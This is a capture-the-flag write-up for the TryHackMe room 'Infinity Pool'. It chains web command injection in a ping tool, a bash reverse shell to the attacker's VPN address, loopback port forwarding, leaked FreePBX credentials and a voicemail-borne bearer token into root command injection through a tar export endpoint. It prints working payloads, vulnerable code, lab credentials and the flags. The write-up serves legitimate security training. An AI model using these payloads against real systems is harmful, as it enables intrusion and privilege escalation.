# **Infinity Pool**

Room: https://tryhackme.com/room/hh-infinitypool-5b3548af

Author: xG//05t  
Date: August 06, 2026

> **Note:** Authorized TryHackMe lab. The instance IP rotates on each deploy; this run used `10.66.162.156`. The credentials and the automation bearer token are also per-instance, so re-pull them each run rather than reusing the literal values below.

> **Educational purpose:** For training only. Do not reuse these techniques against systems you are not authorized to test.

## **Summary**

The public edge site exposes a staff connectivity tool that runs `ping` with `shell=True` and reflects the output. Injecting into the host field gives code execution as `web` and the user flag.

The "three systems on the other side" are not a second network. The edge box is single-homed, and its ARP neighbors are TryHackMe VPN infrastructure, out of scope. The real path is local. Three sibling apps live under `/var/www/infinity_pool`, and two of them bind to loopback only: a watchtower console running as `svc-watch`, and an automation job runner running as `root`. Watchtower authenticates by network position alone, so it hands out FreePBX UCP credentials to any request from loopback. Those are the default UCP template credentials the operator never rotated (CVE-2026-46376). Once logged into UCP, adding the Voicemail widget surfaces a single INBOX message whose caller-ID carries the bearer token for the root automation service. That service's `POST /jobs/export` interpolates the `report` field into a `tar` command without escaping, so a semicolon in the report name runs commands as root.

## **Attack Chain**

```
80  /status -> /internal/netcheck   ping "{host}" shell=True, output reflected
    host = 127.0.0.1;id              -> RCE as web (uid 1001)  -> USER FLAG
    reverse shell over 443           -> caught with penelope

loopback services (ss -tlnp, from the shell):
    127.0.0.1:3000  watchtower (svc-watch)  GET /api/config -> leaks UCP creds
    127.0.0.1:8080  FreePBX 16.0.45 UCP
    127.0.0.1:9000  automation (root)       POST /jobs/export -> needs Bearer token

penelope portfwd 127.0.0.1:8080 -> 127.0.0.1:8080   (also 9000, 3000)

UCP login   FreePBXUCPTemplateCreator : St4yN0t1c3d_2026   (CVE-2026-46376)
    add Voicemail widget -> INBOX message caller-ID = "Automation Key cc_auto_7b3f9a1c4e0d2f6a"

POST 127.0.0.1:9000/jobs/export  (Bearer cc_auto_7b3f9a1c4e0d2f6a)
    {"report":"x; cat /root/root.txt #"}   -> runs as root  -> ROOT FLAG
```

## **1. Recon**

```
rustscan -a 10.66.162.156 --ulimit 5000 -- -n -Pn -sV -sC -oN Infinitypool.nmap
```

```
Nmap scan report for 10.66.162.156
Host is up, received user-set (0.028s latency).
Scanned at 2026-08-06 15:29:29 EDT for 11s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a1:2a:78:99:00:be:93:21:e8:f6:ce:e9:78:4d:14:b7 (ECDSA)
|   256 f9:a3:24:a3:e6:57:c4:ca:4e:13:e4:b4:0f:4c:3c:22 (ED25519)
80/tcp open  http    syn-ack ttl 62 Gunicorn
| http-methods:
|_  Supported Methods: HEAD OPTIONS GET
|_http-server-header: gunicorn
| http-robots.txt: 2 disallowed entries
|_/internal/ /status
|_http-title: Byte Lotus &mdash; Stay Noticed
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 11.71 seconds
```

Two ports: OpenSSH 9.6p1 on Ubuntu 24.04 and a Gunicorn/Flask app on 80. `robots.txt` is handing over the map, so read it, then hit the two disallowed paths:

```
curl -s http://10.66.162.156/robots.txt
# User-agent: *
# Disallow: /internal/
# Disallow: /status
```

Open `http://10.66.162.156/status` in the browser. It is a staff "sister-property connectivity" checker with one host field that posts to `/internal/netcheck`.

## **2. Foothold and user flag**

The `/status` page (Section 1) is a staff connectivity checker: enter a host, it runs a ping and prints the result. A field that feeds a `ping` and reflects output is a classic shell-injection candidate. Test it in the browser's host field:

```
127.0.0.1;id
# uid=1001(web) gid=1001(web) groups=1001(web)
```

The `id` output confirms the field is concatenated into a shell command and the result is reflected. The reflected output is fine for a proof, but the rest of the room needs an interactive shell and port forwarding into loopback, so trade the oracle for a real shell. Start a penelope listener on Kali bound to the VPN interface:

```
penelope -i tun0 -p 443
```

Then inject a reverse shell through the same host field (URL-encode it in the browser, or POST it):

```
curl -s -X POST http://10.66.162.156/internal/netcheck \
  --data-urlencode 'host=127.0.0.1;bash -c "bash -i >& /dev/tcp/<VPN_IP>/443 0>&1"'
```

Penelope catches the session as `web` (uid 1001). From the caught shell:

```
web@tryhackme-2404:~$ id
uid=1001(web) gid=1001(web) groups=1001(web)
```

Read the flag:

```
web@tryhackme-2404:~$ cat /home/web/user.txt
THM{n0_v1s1bl3_3dg3}
```

**User flag:** `THM{n0_v1s1bl3_3dg3}`

Now that you have a shell, read the app source to confirm the sink and that there is nothing else registered:

```
web@tryhackme-2404:~$ ls -lah /var/www/infinity_pool/edge/
total 32K
-rw-r--r-- 1 root root 1.1K app.py
-rw-r--r-- 1 root root   30 requirements.txt
drwxr-xr-x 2 root root 4.0K static
drwxr-xr-x 2 root root 4.0K templates
drwxr-xr-x 5 root root venv
-rw-r--r-- 1 root root   34 wsgi.py

web@tryhackme-2404:~$ cat /var/www/infinity_pool/edge/app.py
```

```python
@app.route("/internal/netcheck", methods=["POST"])
def netcheck():
    host = request.form.get("host", "").strip()
    if not host:
        return render_template("status.html", host="", output="No host supplied.")
    try:
        proc = subprocess.run(
            f"ping -c 1 {host}",     # host goes straight into a shell string
            shell=True,              # shell=True -> metacharacters are interpreted
            capture_output=True,
            text=True,
            timeout=15,              # 15s cap: keep injected commands quick
        )
        output = proc.stdout + proc.stderr   # full output reflected back
    except subprocess.TimeoutExpired:
        output = "Request timed out."
    return render_template("status.html", host=host, output=output)
```

`host` is interpolated into `ping -c 1 {host}` with `shell=True` and both streams are reflected, which is exactly the injection you just used.

> **Note:** Do not run `ffuf` or any high-thread tool back through the `/internal/netcheck` field against port 80. It saturates the single Gunicorn worker and kills the penelope session. Enumerate from the shell instead.

## **3. The horizon is a decoy**

The briefing pushes "three systems on the other side," so check for a second segment before assuming a pivot:

```
web@tryhackme-2404:~$ ip -br a
web@tryhackme-2404:~$ ip neigh
```

The box has a single interface, `ens5`, on one `/18` subnet, with no second NIC and no extra routes. The handful of ARP neighbors sit on the TryHackMe VPN broadcast domain (other participants and lab infrastructure), not on a hidden internal segment, so they are out of scope. The "three systems" are not another subnet. They are on loopback, which the next step confirms.

## **4. Local services**

`web` cannot read other users' socket owners through `ss`, but the listener set is enough to see the shape:

```
web@tryhackme-2404:~$ ss -tlnp
State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      4096      127.0.0.54:53        0.0.0.0:*
LISTEN 0      10         127.0.0.1:5038      0.0.0.0:*
LISTEN 0      2048       127.0.0.1:3000      0.0.0.0:*
LISTEN 0      2048       127.0.0.1:9000      0.0.0.0:*
LISTEN 0      80         127.0.0.1:3306      0.0.0.0:*
LISTEN 0      4096   127.0.0.53%lo:53        0.0.0.0:*
LISTEN 0      2048         0.0.0.0:80        0.0.0.0:*    users:(("gunicorn",pid=931,fd=5),("gunicorn",pid=667,fd=5))
LISTEN 0      10         127.0.0.1:8089      0.0.0.0:*
LISTEN 0      10         127.0.0.1:8088      0.0.0.0:*
LISTEN 0      511        127.0.0.1:8080      0.0.0.0:*
LISTEN 0      4096            [::]:22           [::]:*
```

That is the "no visible edge" idea: from outside the host is two ports, from inside it is a full stack bound to loopback. Only the edge gunicorn on `:80` shows its process (it is yours); the loopback owners are hidden because they belong to other users. `5038` is Asterisk's AMI, a giveaway for a FreePBX box.

The systemd units name the owners directly, and they are world-readable. `cat` the three that match the `/var/www/infinity_pool` tree. The automation unit is the important one:

```
web@tryhackme-2404:~$ cat /etc/systemd/system/cc-automation.service
[Unit]
Description=Closed Circuit - Automation job runner (loopback, root)
After=network.target redis-server.service

[Service]
User=root
Group=root
WorkingDirectory=/var/www/infinity_pool/automation
EnvironmentFile=/var/www/infinity_pool/automation/automation.env
ExecStart=/var/www/infinity_pool/automation/venv/bin/gunicorn --workers 1 --bind 127.0.0.1:9000 wsgi:app
Restart=on-failure
RestartSec=2

[Install]
WantedBy=multi-user.target
```

The other two units are the same shape. Their key lines:

```
cc-watchtower.service   User=svc-watch   --bind 127.0.0.1:3000
cc-edge.service         User=web         --bind 0.0.0.0:80
```

That settles which account each service runs as:

```
edge        User=web         0.0.0.0:80      <- foothold
watchtower  User=svc-watch   127.0.0.1:3000
automation  User=root        127.0.0.1:9000  <- runs as root, escalation target
```

Two things fall out of the automation unit: it runs as **root**, and its bearer token is loaded from `EnvironmentFile=/var/www/infinity_pool/automation/automation.env` (root-only, so `web` cannot read it directly). The remaining loopback ports (8080 Apache, 8088/8089 Asterisk, 5038 AMI, 3306 MariaDB) are the FreePBX stack.

## **5. Watchtower leaks the UCP credentials**

Watchtower (`svc-watch`, port 3000) authenticates by network position, so from the `web` shell on the box it answers freely. Hit the index first and let it name its own routes:

```
web@tryhackme-2404:~$ curl -s -m 5 http://127.0.0.1:3000/
...
<h1>Surveillance operations</h1>
<p class="muted">Loopback-only console. Authenticated by network position.</p>
...
<div class="tile"><b>root</b><span class="muted">automation worker</span></div>
...
<p class="muted">Service endpoints: <code>/api/health</code> &middot; <code>/api/config</code></p>
```

The page states the design outright: the console trusts loopback ("authenticated by network position"), a tile confirms the automation worker runs as `root`, and the footer names its two endpoints. Follow them:

```
web@tryhackme-2404:~$ curl -s -m 5 http://127.0.0.1:3000/api/health
{"bind":"127.0.0.1:3000","service":"watchtower","status":"ok"}

web@tryhackme-2404:~$ curl -s -m 5 http://127.0.0.1:3000/api/config; echo
{"automation_endpoint":"http://127.0.0.1:9000","note":"internal network only -- do not expose","ops_note":"UCP still on default template creds (FreePBXUCPTemplateCreator) -- ROTATE.","telephony_pass":"St4yN0t1c3d_2026","telephony_portal":"http://127.0.0.1:8080/ucp","telephony_user":"FreePBXUCPTemplateCreator"}
```

`/api/config` is a credential dump: `FreePBXUCPTemplateCreator` / `St4yN0t1c3d_2026` for the UCP portal at `127.0.0.1:8080/ucp`, still the default template login per the ops note. The `automation_endpoint` field points at the root worker on 9000, which documents itself at `/health`:

```
web@tryhackme-2404:~$ curl -s -m 5 http://127.0.0.1:9000/health; echo
{"endpoints":{"GET /health":"service status","POST /jobs/export":{"auth":"Authorization: Bearer <automation key>","body":{"report":"<report name>"},"desc":"archive the latest data export"}},"runs_as":"root","service":"automation","status":"ok"}
```

So the root worker exposes one action: `POST /jobs/export`, Bearer-authenticated, taking a `report` name, running as root. Root is one authenticated request away; the only missing piece is the bearer token.

## **6. Forward the loopback services to Kali**

UCP is on `127.0.0.1:8080` and is far easier to drive in a real browser (cookies, CSRF tokens, heavy JS). Penelope has port forwarding built in, so no `chisel`/`ligolo` binary is dropped on the target. From the penelope session menu, forward the three loopback services straight through on the same local ports (arrow notation, not SSH `-L`):

```
(Penelope)-(Session [1])> portfwd 127.0.0.1:8080 -> 127.0.0.1:8080
[+] Setup Port Forwarding: 127.0.0.1:8080 -> 127.0.0.1:8080
portfwd 127.0.0.1:9000 -> 127.0.0.1:9000
portfwd 127.0.0.1:3000 -> 127.0.0.1:3000
```

> **Note:** Keep the local port equal to the remote port for 8080. FreePBX scopes its absolute URLs and cookies to `127.0.0.1:8080`, so remapping to a different local port causes redirect loops on login.

Now open UCP in the browser at `http://127.0.0.1:8080/ucp/` and log in:

```
Username: FreePBXUCPTemplateCreator
Password: St4yN0t1c3d_2026
```

You land in UCP with an empty portal. A fresh template account has no saved dashboard yet, which is the first thing Section 7 sets up.

> **Note:** The same credential does not work at `/admin/`. This account is a User Manager template user with UCP access only, so the path runs through the user portal, not the admin panel.

## **7. Read the bearer token from voicemail**

The automation service loads its token from `EnvironmentFile=/var/www/infinity_pool/automation/automation.env` (Section 4), which is root-only, so `web` cannot read it off disk. It is reachable through UCP instead: a voicemail is waiting in the template account's mailbox.

In the browser (logged into UCP from Section 6):

1. Create a dashboard if you do not have one (top of the UCP page, e.g. name it `Hack`).
2. Click **+** (Add Widget) and add the **Voicemail** widget.
3. The widget loads with the INBOX shown, and the single message appears immediately:

```
Tue, Jun 30, 2026 9:31 AM    "Automation Key cc_auto_7b3f9a1c4e0d2f6a" <9000>
```

The Caller ID is not a phone number, it is the token planted as the caller name. `cc_auto_7b3f9a1c4e0d2f6a` is the automation service's bearer key: it is labelled "Automation Key," and the call came from extension `<9000>`, the automation service's own port. That is the value the root `/jobs/export` endpoint asks for.

## **8. Root**

The automation service on `127.0.0.1:9000` takes the token you just read. You already have a shell on the box, and the service is on loopback there, so one `curl` finishes the room. First send a normal request to see the service echo the exact command it runs as root:

```
web@tryhackme-2404:~$ curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H 'Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a' \
  -H 'Content-Type: application/json' \
  -d '{"report":"latest"}'
{"command":"tar czf /var/automation/exports/latest.tgz /var/automation/data 2>&1","output":"..."}
```

`report` is dropped into that command unescaped. Break out with `;` and end with ` #` so the trailing `.tgz` is commented out and the output stays clean:

```
web@tryhackme-2404:~$ curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H 'Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a' \
  -H 'Content-Type: application/json' \
  -d '{"report":"x; cat /root/root.txt #"}'
{"command":"tar czf /var/automation/exports/x; cat /root/root.txt #.tgz /var/automation/data 2>&1","output":"THM{tr4c3d_t0_th3_h0r1z0n}\ntar: Cowardly refusing to create an empty archive\nTry 'tar --help' or 'tar --usage' for more information.\n"}
```

The flag is in the `output` field.

**Root flag:** `THM{tr4c3d_t0_th3_h0r1z0n}`

> **Note:** Without the trailing `#`, `.tgz` sticks to your last word (`cat /root/root.txt.tgz` -> file not found). The `#` fixes that. The exact same request works over the portfwd from Kali (`curl ... http://127.0.0.1:9000/...`), or in the browser: open a tab at `http://127.0.0.1:9000/health` and run the request from the DevTools console with `fetch("/jobs/export", { method:"POST", headers:{ "Authorization":"Bearer cc_auto_7b3f9a1c4e0d2f6a", "Content-Type":"application/json" }, body: JSON.stringify({ report:"x; cat /root/root.txt #" }) }).then(r=>r.json()).then(console.log)`.

## **9. Cleanup**

Each `tar` call may leave a stray `.tgz`. Remove them as root through the same endpoint:

```
curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H 'Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a' \
  -H 'Content-Type: application/json' \
  -d '{"report":"c; rm -f /var/automation/exports/*.tgz /var/automation/exports/x* #"}'
```

Tear down the penelope forwards (bare `portfwd` to list, then remove each) and clear the cookie jar you used on Kali. Because the tunneling was done through penelope, nothing was written to the target, so there is no `chisel`/`ligolo` binary to clean up.

## **Flags**

```
User:  THM{n0_v1s1bl3_3dg3}
Root:  THM{tr4c3d_t0_th3_h0r1z0n}
```

## **Root cause chain**

1. `subprocess(..., shell=True)` on unsanitized input (`/internal/netcheck`).
2. An internal console that authenticates by "network position" and serves credentials in cleartext.
3. Shipping on hard-coded UCP template credentials that were never rotated (CVE-2026-46376).
4. A privileged token distributed as call metadata, readable by any authenticated UCP user.
5. A root service that interpolates a request field into a shell command without escaping.

## **Appendix: Key files**

Full copies of the artifacts referenced above, each with the command that retrieves it, so this document stands alone.

### `/var/www/infinity_pool/edge/app.py` (the foothold sink)

```
web@tryhackme-2404:~$ cat /var/www/infinity_pool/edge/app.py
```

```python
import subprocess
from flask import Flask, render_template, request, send_from_directory

app = Flask(__name__)


@app.route("/")
def index():
    return render_template("index.html")


@app.route("/status")
def status():
    return render_template("status.html", host="", output="")


@app.route("/internal/netcheck", methods=["POST"])
def netcheck():
    host = request.form.get("host", "").strip()
    if not host:
        return render_template("status.html", host="", output="No host supplied.")
    try:
        proc = subprocess.run(
            f"ping -c 1 {host}",     # unsanitized host -> shell string
            shell=True,              # metacharacters interpreted
            capture_output=True,
            text=True,
            timeout=15,
        )
        output = proc.stdout + proc.stderr   # reflected to the page
    except subprocess.TimeoutExpired:
        output = "Request timed out."
    return render_template("status.html", host=host, output=output)


@app.route("/robots.txt")
def robots():
    return send_from_directory(app.static_folder, "robots.txt", mimetype="text/plain")


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)
```

### The three service units (world-readable)

```
web@tryhackme-2404:~$ cat /etc/systemd/system/cc-{automation,watchtower,edge}.service
```

```
# cc-automation.service  (runs as ROOT, loopback 9000; token in the EnvironmentFile)
[Unit]
Description=Closed Circuit - Automation job runner (loopback, root)
After=network.target redis-server.service
[Service]
User=root
Group=root
WorkingDirectory=/var/www/infinity_pool/automation
EnvironmentFile=/var/www/infinity_pool/automation/automation.env
ExecStart=/var/www/infinity_pool/automation/venv/bin/gunicorn --workers 1 --bind 127.0.0.1:9000 wsgi:app
Restart=on-failure
RestartSec=2
[Install]
WantedBy=multi-user.target

# cc-watchtower.service  (runs as svc-watch, loopback 3000)
[Unit]
Description=Closed Circuit - Watchtower ops console (loopback)
After=network.target
[Service]
User=svc-watch
Group=svc-watch
WorkingDirectory=/var/www/infinity_pool/watchtower
ExecStart=/var/www/infinity_pool/watchtower/venv/bin/gunicorn --workers 1 --bind 127.0.0.1:3000 wsgi:app
Restart=on-failure
RestartSec=2
[Install]
WantedBy=multi-user.target

# cc-edge.service  (runs as web, public 0.0.0.0:80 -> the foothold)
[Unit]
Description=Closed Circuit - edge booking site (public)
After=network.target
[Service]
User=web
Group=web
WorkingDirectory=/var/www/infinity_pool/edge
ExecStart=/var/www/infinity_pool/edge/venv/bin/gunicorn --workers 1 --bind 0.0.0.0:80 wsgi:app
AmbientCapabilities=CAP_NET_BIND_SERVICE
Restart=on-failure
RestartSec=2
[Install]
WantedBy=multi-user.target
```

### Watchtower credential leak

```
web@tryhackme-2404:~$ curl -s http://127.0.0.1:3000/api/config
{"automation_endpoint":"http://127.0.0.1:9000","note":"internal network only -- do not expose","ops_note":"UCP still on default template creds (FreePBXUCPTemplateCreator) -- ROTATE.","telephony_pass":"St4yN0t1c3d_2026","telephony_portal":"http://127.0.0.1:8080/ucp","telephony_user":"FreePBXUCPTemplateCreator"}
```

### Automation endpoint (the root sink)

```
web@tryhackme-2404:~$ curl -s http://127.0.0.1:9000/health
{"endpoints":{"GET /health":"service status","POST /jobs/export":{"auth":"Authorization: Bearer <automation key>","body":{"report":"<report name>"},"desc":"archive the latest data export"}},"runs_as":"root","service":"automation","status":"ok"}
```

The service runs, as root: `tar czf /var/automation/exports/<report>.tgz /var/automation/data 2>&1`, with `<report>` interpolated unescaped. Payload `{"report":"x; cat /root/root.txt #"}` breaks out with `;` and comments the trailing `.tgz` with `#`.

### Credentials and secrets recovered (per-instance, re-pull each deploy)

```
UCP portal:      FreePBXUCPTemplateCreator : St4yN0t1c3d_2026   (leaked by watchtower /api/config)
Automation key:  cc_auto_7b3f9a1c4e0d2f6a                       (voicemail caller-ID, ext <9000>)
User flag:       THM{n0_v1s1bl3_3dg3}
Root flag:       THM{tr4c3d_t0_th3_h0r1z0n}
```
